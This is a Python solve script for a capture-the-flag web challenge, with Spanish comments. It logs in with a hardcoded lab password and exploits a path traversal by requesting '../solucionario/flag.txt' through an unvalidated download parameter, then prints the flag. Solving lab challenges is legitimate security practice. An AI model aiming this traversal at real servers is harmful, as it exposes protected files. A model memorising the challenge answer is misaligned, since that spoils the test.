#!/usr/bin/env python3
"""EduLab #49 — El archivo oculto (path traversal).

Inicia sesion como ana y descarga ../solucionario/flag.txt a traves de
GET /api/materials/download?file=, que concatena el parametro a la ruta del
catalogo publico sin validacion.

Solo usa la stdlib.
"""

import json
import sys
import time
import urllib.error
import urllib.request

BASE = "http://chals.tropicalhunters.com:9015"
USERNAME = "ana"
PASSWORD = "VPJPW5HAYuAUP8uf"
TRAVERSAL = "../solucionario/flag.txt"


def req(path, *, data=None, cookies=None, timeout=10):
    headers = {"content-type": "application/json"} if data is not None else {}
    if cookies:
        headers["cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
    r = urllib.request.Request(
        BASE + path,
        data=json.dumps(data).encode() if data is not None else None,
        headers=headers,
        method="POST" if data is not None else "GET",
    )
    for attempt in range(3):
        try:
            with urllib.request.urlopen(r, timeout=timeout) as resp:
                return resp.status, dict(resp.headers), resp.read().decode()
        except urllib.error.HTTPError as e:
            return e.code, dict(e.headers), e.read().decode()
        except (urllib.error.URLError, ConnectionError, OSError):
            if attempt == 2:
                raise
            time.sleep(2)
    raise RuntimeError("sin respuesta")


def login():
    status, _, body = req(
        "/api/auth/login", data={"username": USERNAME, "password": PASSWORD}
    )
    if status != 200:
        sys.exit(f"login fallo: HTTP {status} {body[:200]}")
    raw = next((v for k, v in _.items() if k.lower() == "set-cookie"), "")
    token = None
    for part in raw.split(","):
        kv = part.split(";")[0]
        if kv.startswith("edulab_token="):
            token = kv.split("=", 1)[1].strip()
    if not token:
        sys.exit("no se obtuvo edulab_token")
    return token


def main():
    token = login()
    status, _, body = req(
        "/api/materials/download?file=" + TRAVERSAL,
        cookies={"edulab_token": token},
    )
    if status != 200:
        sys.exit(f"descarga fallo: HTTP {status} {body[:200]}")
    flag = body.strip().splitlines()[-1]
    if not (flag.startswith("TH{") and flag.endswith("}")):
        sys.exit(f"respuesta inesperada: {body[:200]}")
    print(f"[+] FLAG: {flag}")


if __name__ == "__main__":
    main()
